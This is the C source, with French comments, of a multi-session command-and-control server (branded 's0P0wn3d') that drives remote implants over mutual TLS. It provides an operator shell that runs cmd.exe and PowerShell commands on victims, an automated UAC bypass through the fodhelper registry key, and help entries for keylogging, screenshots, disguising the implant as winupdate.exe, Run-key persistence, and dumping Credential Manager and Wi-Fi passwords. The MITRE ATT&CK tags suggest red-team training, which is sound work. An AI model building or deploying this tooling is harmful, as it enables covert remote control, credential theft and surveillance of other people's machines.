/*
 * c2_server.c — Serveur C2 multi-client avec TLS mutuel (mTLS).
 *
 * Architecture :
 *   - Un thread d'écoute (accept_thread) tourne en arrière-plan et accepte
 *     les connexions TLS entrantes. Chaque implant connecté est enregistré
 *     comme une "session" avec un identifiant unique (0, 1, 2…).
 *   - Le thread principal gère l'interface opérateur : menu de sélection
 *     des sessions et shell interactif par session.
 *   - La première connexion est automatiquement sélectionnée (pas besoin
 *     de taper 'use 0').
 *
 * Commandes du menu principal [C2]> :
 *   sessions / list   — affiche toutes les sessions (actives et mortes)
 *   use <id>          — entre dans le shell interactif d'une session
 *   exit / quit       — ferme toutes les sessions et quitte le C2
 *   help              — affiche l'aide
 *
 * Commandes dans une session [S<id>]> :
 *   <commande>        — exécutée par l'implant via cmd.exe (T1059.003)
 *   ps <commande>     — exécutée via PowerShell (T1059.001)
 *   elevate           — élévation de privilèges UAC bypass (T1548.002),
 *                        l'implant détecte son propre chemin, lance fodhelper,
 *                        et le C2 switch automatiquement sur la session admin
 *   bg / background   — retour au menu principal sans fermer la session
 *   close             — ferme la session (kill l'implant) et retour au menu
 *   exit              — envoie 'exit' à l'implant (il s'arrête)
 *
 * Protocole implant :
 *   - Les commandes sont envoyées en clair sur le canal TLS.
 *   - Les réponses se terminent par le marqueur "\x00END" (4 octets).
 *   - 'exit' provoque un ack "BYE" de l'implant puis déconnexion.
 *
 * MITRE ATT&CK :
 *   T1071.001 — Application Layer Protocol (HTTPS/TLS)
 *   T1573.001 — Encrypted Channel (mTLS)
 *
 * Compilation (Linux / Ubuntu) :
 *   gcc -Wall -Wextra -O2 -o c2_server c2_server.c tls.c \
 *       -lssl -lcrypto -lpthread
 */

#include "tls.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <time.h>

#define BUFFER_SIZE   4096     /* taille max d'une réponse de l'implant   */
#define MAX_CMD_LEN   1024     /* taille max d'une commande opérateur     */
#define MAX_SESSIONS  32       /* nombre max de sessions simultanées      */

/* ========================= Couleurs ANSI ========================= */

#define C_RESET   "\033[0m"
#define C_RED     "\033[1;31m"
#define C_GREEN   "\033[1;32m"
#define C_YELLOW  "\033[1;33m"
#define C_CYAN    "\033[1;36m"
#define C_WHITE   "\033[1;37m"
#define C_DIM     "\033[2m"

/* ========================= Gestion des sessions ========================= */

typedef struct {
    int          id;           /* identifiant unique (0, 1, 2…)           */
    tls_conn    *conn;         /* connexion TLS vers l'implant            */
    char         info[128];    /* description affichée dans 'sessions'    */
    int          alive;        /* 1 = active, 0 = déconnectée/fermée     */
    int          elevated;     /* 1 = session admin (post-UAC bypass)     */
    time_t       connected_at; /* timestamp de connexion                  */
    pthread_t    tid;          /* réservé pour usage futur                */
} session_t;

static session_t       g_sessions[MAX_SESSIONS];
static int             g_session_count = 0;
static pthread_mutex_t g_lock = PTHREAD_MUTEX_INITIALIZER;

static int g_listener_fd = -1; /* fd du socket d'écoute TCP              */

/*
 * add_session — Enregistre une nouvelle connexion dans le tableau global.
 * Thread-safe (protégé par g_lock).
 * Retourne l'ID de la session, ou -1 si le max est atteint.
 */
static int add_session(tls_conn *c) {
    pthread_mutex_lock(&g_lock);
    if (g_session_count >= MAX_SESSIONS) {
        pthread_mutex_unlock(&g_lock);
        return -1;
    }
    int id = g_session_count;
    g_sessions[id].id           = id;
    g_sessions[id].conn         = c;
    g_sessions[id].alive        = 1;
    g_sessions[id].elevated     = 0;
    g_sessions[id].connected_at = time(NULL);
    snprintf(g_sessions[id].info, sizeof(g_sessions[id].info),
             "Implant #%d (%s)", id, tls_version(c));
    g_session_count++;
    pthread_mutex_unlock(&g_lock);
    return id;
}

/* ========================= Bannière ========================= */

static void print_banner(const char *ip, int port) {
    printf("\n");
    printf(C_RED
        "  ╔═══════════════════════════════════════════════╗\n"
        "  ║                                               ║\n"
        "  ║           s0P0wn3d  —  C2 Server              ║\n"
        "  ║         Command & Control Framework            ║\n"
        "  ║                                               ║\n"
        "  ╚═══════════════════════════════════════════════╝\n"
        C_RESET "\n");
    printf(C_DIM "  ───────────────────────────────────────────────\n" C_RESET);
    printf("  " C_CYAN "Protocole" C_RESET "   mTLS 1.3 (certificats mutuels)\n");
    printf("  " C_CYAN "Ecoute" C_RESET "      %s:%d\n", ip, port);
    printf("  " C_CYAN "Sessions" C_RESET "    max %d\n", MAX_SESSIONS);
    printf(C_DIM "  ───────────────────────────────────────────────\n" C_RESET);
    printf("\n");
}

/* ========================= Thread d'écoute ========================= */

/*
 * accept_thread — Boucle infinie qui accepte les connexions TLS entrantes.
 * Tourne dans un thread séparé pour que le menu principal reste réactif.
 * Chaque nouvelle connexion est ajoutée au tableau g_sessions.
 */
static void *accept_thread(void *arg) {
    (void)arg;
    while (1) {
        /* Bloque jusqu'à la prochaine connexion TLS (handshake mTLS inclus) */
        tls_conn *c = tls_accept_on(g_listener_fd);
        if (!c) continue;

        int id = add_session(c);
        if (id < 0) {
            fprintf(stderr, C_RED "[!] Max sessions atteint, connexion refusée" C_RESET "\n");
            tls_close(c);
            continue;
        }
        /* Notification dans le terminal (peut interrompre l'affichage du prompt) */
        printf("\n" C_GREEN "[+] Nouvelle session #%d" C_RESET " (%s)\n", id, tls_version(c));
        printf(C_CYAN "[C2]> " C_RESET);
        fflush(stdout);
    }
    return NULL;
}

/* ========================= Shell interactif ========================= */

/*
 * interact — Shell interactif avec une session.
 *
 * L'opérateur tape des commandes qui sont envoyées à l'implant via TLS.
 * Les réponses sont affichées jusqu'au marqueur "\x00END".
 *
 * Commandes locales (interceptées côté C2, pas envoyées à l'implant) :
 *   bg/background  — retour au menu sans fermer la connexion
 *   close          — envoie 'exit' à l'implant et ferme la session
 *   elevate        — UAC bypass : envoie 'elevate' à l'implant, attend
 *                     la nouvelle session élevée, puis switch dessus
 *
 * La fonction est récursive : 'elevate' appelle interact() sur la
 * nouvelle session élevée. Quand on fait 'bg' depuis la session élevée,
 * on revient dans la session parente, puis un autre 'bg' ramène au menu.
 */
static void interact(session_t *s) {
    char cmd[MAX_CMD_LEN];
    char buf[BUFFER_SIZE];
    int  n;

    printf("\n" C_GREEN "[+] Session #%d" C_RESET " — %s", s->id, s->info);
    if (s->elevated)
        printf(" [" C_RED "admin" C_RESET "]");
    else
        printf(" [user]");
    printf("\n" C_DIM "    Tapez 'help' pour la liste des commandes" C_RESET "\n\n");

    for (;;) {
        if (s->elevated)
            printf(C_RED "[S%d|admin]> " C_RESET, s->id);
        else
            printf(C_CYAN "[S%d|user]> " C_RESET, s->id);
        fflush(stdout);

        if (fgets(cmd, sizeof(cmd), stdin) == NULL)
            break;

        /* Nettoyage du '\n' final */
        size_t len = strlen(cmd);
        if (len > 0 && cmd[len - 1] == '\n')
            cmd[--len] = '\0';
        if (len == 0)
            continue;

        /* --- Commandes locales (pas envoyées à l'implant) --- */

        /* bg : retour au menu principal, la session reste ouverte */
        if (strcmp(cmd, "background") == 0 || strcmp(cmd, "bg") == 0)
            break;

        /* help : affiche toutes les commandes disponibles */
        if (strcmp(cmd, "help") == 0) {
            printf("\n");
            printf(C_YELLOW "  --- Commandes C2 (locales) ---" C_RESET "\n");
            printf("  " C_WHITE "bg / background" C_RESET "       retour au menu principal\n");
            printf("  " C_WHITE "close" C_RESET "                 fermer la session (kill implant)\n");
            printf("  " C_WHITE "help" C_RESET "                  cette aide\n");
            printf("\n");
            printf(C_YELLOW "  --- Commandes implant ---" C_RESET "\n");
            printf("  " C_WHITE "<commande>" C_RESET "            execution via cmd.exe\n");
            printf("  " C_WHITE "ps <commande>" C_RESET "         execution via PowerShell\n");
            printf("  " C_WHITE "sh <commande>" C_RESET "         shell built-in natif (ls, cd, pwd, cat, whoami, sysinfo, ps, netstat, help)\n");
            printf("  " C_WHITE "elevate" C_RESET "               UAC bypass auto — lance une session admin\n");
            printf("  " C_WHITE "privesc <exe_path>" C_RESET "    UAC bypass manuel — lance un exe en admin\n");
            printf("  " C_WHITE "keylog_start" C_RESET "          demarrer le keylogger\n");
            printf("  " C_WHITE "keylog_stop" C_RESET "           arreter le keylogger\n");
            printf("  " C_WHITE "keylog_dump" C_RESET "           recuperer les frappes capturees\n");
            printf("  " C_WHITE "screenshot [path]" C_RESET "     capture d'ecran PNG sur la cible\n");
            printf("  " C_WHITE "masquerade_install" C_RESET "    copie vers %%APPDATA%%\\winupdate.exe\n");
            printf("  " C_WHITE "masquerade_remove" C_RESET "     supprime la copie masquee\n");
            printf("  " C_WHITE "masquerade_status" C_RESET "     etat de la copie masquee\n");
            printf("  " C_WHITE "persist_install" C_RESET "       installe la persistance (Registry Run Key)\n");
            printf("  " C_WHITE "persist_remove" C_RESET "        supprime la persistance\n");
            printf("  " C_WHITE "persist_status" C_RESET "        verifie si la persistance est active\n");
            printf("  " C_WHITE "loot_creds" C_RESET "            dump Windows Credential Manager\n");
            printf("  " C_WHITE "loot_wifi" C_RESET "             extraction mots de passe Wi-Fi\n");
            printf("  " C_WHITE "exit" C_RESET "                  arret definitif de l'implant\n");
            printf("\n");
            continue;
        }

        /* close : envoie 'exit' à l'implant pour le tuer, puis retour menu */
        if (strcmp(cmd, "close") == 0) {
            tls_send(s->conn, "exit", 4);
            tls_recv(s->conn, buf, sizeof(buf) - 1); /* ack "BYE" */
            printf(C_YELLOW "[*] Session #%d fermée" C_RESET "\n", s->id);
            tls_close(s->conn);
            s->conn  = NULL;
            s->alive = 0;
            break;
        }

        if (!s->alive) {
            printf(C_RED "[!] Session morte" C_RESET "\n");
            break;
        }

        /* elevate : UAC bypass automatique via fodhelper.exe (T1548.002)
         *
         * Fonctionnement :
         *   1. Envoie "elevate" à l'implant
         *   2. L'implant détecte son propre chemin (GetModuleFileNameA)
         *   3. L'implant écrit le chemin dans la clé de registre
         *      HKCU\Software\Classes\ms-settings\Shell\Open\command
         *   4. L'implant lance fodhelper.exe (auto-elevate, pas de prompt UAC)
         *   5. fodhelper lit la clé de registre et exécute l'implant en admin
         *   6. L'implant élevé se connecte au C2 → nouvelle session
         *   7. Le C2 détecte la nouvelle session et switch dessus
         */
        if (strcmp(cmd, "elevate") == 0) {
            int before = g_session_count;

            /* Envoie la commande à l'implant */
            if (tls_send(s->conn, "elevate", 7) <= 0) {
                printf(C_RED "[!] Envoi échoué — connexion perdue" C_RESET "\n");
                s->alive = 0;
                break;
            }

            /* Affiche la réponse de l'implant (succès ou erreur) */
            while ((n = tls_recv(s->conn, buf, sizeof(buf) - 1)) > 0) {
                buf[n] = '\0';
                fputs(buf, stdout);
                if (n >= 4 && memcmp(buf + n - 4, "\x00END", 4) == 0)
                    break;
                if (n < (int)sizeof(buf) - 1)
                    break;
            }

            /* Attend que l'implant élevé se connecte (max 10 secondes) */
            printf("\n" C_YELLOW "[*] Attente de la session élevée…" C_RESET "\n");
            fflush(stdout);
            for (int w = 0; w < 20; w++) {
                usleep(500000); /* 500ms par itération, 20 × 500ms = 10s max */
                if (g_session_count > before) break;
            }

            /* Si une nouvelle session est apparue, on switch dessus */
            if (g_session_count > before) {
                int new_id = g_session_count - 1;
                g_sessions[new_id].elevated = 1;
                printf(C_GREEN "[+] Session élevée #%d connectée !" C_RESET "\n", new_id);
                interact(&g_sessions[new_id]); /* appel récursif */
            } else {
                printf(C_RED "[!] Timeout — aucune nouvelle session détectée" C_RESET "\n");
            }
            continue;
        }

        /* --- Commandes envoyées à l'implant --- */

        if (tls_send(s->conn, cmd, (int)len) <= 0) {
            printf("\n");
            printf(C_RED "  ╔══════════════════════════════════════════╗\n");
            printf(      "  ║  Connexion perdue — session #%-3d         ║\n", s->id);
            printf(      "  ╚══════════════════════════════════════════╝" C_RESET "\n\n");
            s->alive = 0;
            break;
        }

        /* exit : l'implant s'arrête complètement (pas juste la session) */
        if (strcmp(cmd, "exit") == 0) {
            tls_recv(s->conn, buf, sizeof(buf) - 1); /* ack "BYE" */
            printf(C_YELLOW "[*] Session #%d fermée" C_RESET "\n", s->id);
            tls_close(s->conn);
            s->conn  = NULL;
            s->alive = 0;
            break;
        }

        /* Réception de la sortie de la commande.
         * L'implant envoie la sortie suivie de "\x00END" (marqueur de fin).
         * On boucle tant qu'on n'a pas reçu le marqueur. */
        while ((n = tls_recv(s->conn, buf, sizeof(buf) - 1)) > 0) {
            buf[n] = '\0';
            fputs(buf, stdout);
            fflush(stdout);

            /* Détecte le marqueur de fin "\x00END" (4 derniers octets) */
            if (n >= 4 && memcmp(buf + n - 4, "\x00END", 4) == 0)
                break;
            /* Réponse courte : tout reçu en un seul SSL_read */
            if (n < (int)sizeof(buf) - 1)
                break;
        }
        if (n <= 0) {
            printf("\n");
            printf(C_RED "  ╔══════════════════════════════════════════╗\n");
            printf(      "  ║  Connexion perdue — session #%-3d         ║\n", s->id);
            printf(      "  ╚══════════════════════════════════════════╝" C_RESET "\n\n");
            s->alive = 0;
            break;
        }
        printf("\n");
    }
}

/* ========================= Point d'entrée ========================= */

int main(int argc, char *argv[]) {
    const char *ip;
    char        cmd[MAX_CMD_LEN];
    pthread_t   accept_tid;

    /* Charge la configuration depuis .env (SERVER_BIND_IP, SERVER_PORT, certs) */
    cfg_load(".env");
    ip = (argc >= 2) ? argv[1] : cfg_get("SERVER_BIND_IP", "0.0.0.0");

    /* Initialisation réseau (WSAStartup sur Windows, no-op sur Linux) */
    if (tls_init() != 0) {
        fprintf(stderr, C_RED "[!] Init réseau impossible" C_RESET "\n");
        return 1;
    }

    print_banner(ip, cfg_port());

    /* Crée le socket d'écoute TCP (bind + listen) */
    g_listener_fd = tls_listen(ip, cfg_port());
    if (g_listener_fd < 0) {
        fprintf(stderr, C_RED "[!] Impossible d'écouter sur %s:%d" C_RESET "\n", ip, cfg_port());
        return 1;
    }

    /* Lance le thread d'écoute en arrière-plan.
     * Il accepte les connexions TLS et les ajoute à g_sessions[]. */
    pthread_create(&accept_tid, NULL, accept_thread, NULL);
    pthread_detach(accept_tid);

    /* Attend la première connexion d'un implant avant d'afficher le prompt.
     * Polling toutes les 200ms sur g_session_count (modifié par accept_thread). */
    printf(C_YELLOW "[*] En attente de connexion…" C_RESET "\n");
    fflush(stdout);

    while (g_session_count == 0)
        usleep(200000);

    /* Auto-entre dans la première session (pas besoin de 'use 0') */
    printf(C_GREEN "[+] Implant connecté — session #0" C_RESET "\n");
    interact(&g_sessions[0]);

    /* --- Menu principal --- */
    /* On arrive ici quand l'opérateur fait 'bg' depuis une session,
     * ou quand une session se ferme (close/exit/déconnexion). */
    for (;;) {
        printf(C_CYAN "[C2]> " C_RESET);
        fflush(stdout);

        if (fgets(cmd, sizeof(cmd), stdin) == NULL)
            break;

        size_t len = strlen(cmd);
        if (len > 0 && cmd[len - 1] == '\n')
            cmd[--len] = '\0';
        if (len == 0)
            continue;

        /* sessions : affiche le tableau de toutes les sessions */
        if (strcmp(cmd, "sessions") == 0 || strcmp(cmd, "list") == 0) {
            pthread_mutex_lock(&g_lock);
            printf("\n");
            printf(C_DIM "  %-4s  %-8s  %-10s  %-7s  %s" C_RESET "\n",
                   "ID", "Etat", "Connecte", "Niveau", "Info");
            printf(C_DIM "  ----  --------  ----------  -------  --------------------" C_RESET "\n");
            for (int i = 0; i < g_session_count; i++) {
                char timebuf[16];
                struct tm *tm_info = localtime(&g_sessions[i].connected_at);
                strftime(timebuf, sizeof(timebuf), "%H:%M:%S", tm_info);

                const char *state_color = g_sessions[i].alive ? C_GREEN : C_RED;
                const char *state_text  = g_sessions[i].alive ? "active" : "morte";

                printf("  %-4d  %s%-8s" C_RESET "  %-10s  ", i, state_color, state_text, timebuf);
                if (g_sessions[i].elevated)
                    printf(C_RED "admin  " C_RESET " ");
                else
                    printf("user    ");
                printf("%s\n", g_sessions[i].info);
            }
            if (g_session_count == 0)
                printf("  " C_DIM "(aucune session)" C_RESET "\n");
            printf("\n");
            pthread_mutex_unlock(&g_lock);
            continue;
        }

        /* use <id> : entre dans le shell interactif d'une session */
        if (strncmp(cmd, "use ", 4) == 0) {
            int id = atoi(cmd + 4);
            pthread_mutex_lock(&g_lock);
            if (id < 0 || id >= g_session_count) {
                printf(C_RED "[!] Session #%d invalide" C_RESET "\n", id);
                pthread_mutex_unlock(&g_lock);
                continue;
            }
            if (!g_sessions[id].alive) {
                printf(C_RED "[!] Session #%d morte" C_RESET "\n", id);
                pthread_mutex_unlock(&g_lock);
                continue;
            }
            session_t *s = &g_sessions[id];
            pthread_mutex_unlock(&g_lock);
            interact(s);
            continue;
        }

        /* exit/quit : ferme proprement toutes les sessions et quitte */
        if (strcmp(cmd, "exit") == 0 || strcmp(cmd, "quit") == 0) {
            printf(C_YELLOW "[*] Fermeture du C2…" C_RESET "\n");
            pthread_mutex_lock(&g_lock);
            for (int i = 0; i < g_session_count; i++) {
                if (g_sessions[i].alive && g_sessions[i].conn) {
                    tls_send(g_sessions[i].conn, "exit", 4);
                    tls_close(g_sessions[i].conn);
                    g_sessions[i].conn  = NULL;
                    g_sessions[i].alive = 0;
                }
            }
            pthread_mutex_unlock(&g_lock);
            break;
        }

        if (strcmp(cmd, "help") == 0) {
            printf("\n");
            printf(C_YELLOW "  --- Menu principal ---" C_RESET "\n");
            printf("  " C_WHITE "sessions / list" C_RESET "   lister les sessions\n");
            printf("  " C_WHITE "use <id>" C_RESET "          interagir avec une session\n");
            printf("  " C_WHITE "exit / quit" C_RESET "       quitter le C2\n");
            printf("  " C_WHITE "help" C_RESET "              cette aide\n");
            printf("\n");
            continue;
        }

        printf(C_RED "[!] Commande inconnue." C_RESET " Tapez " C_WHITE "help" C_RESET "\n");
    }

    tls_cleanup();
    return 0;
}
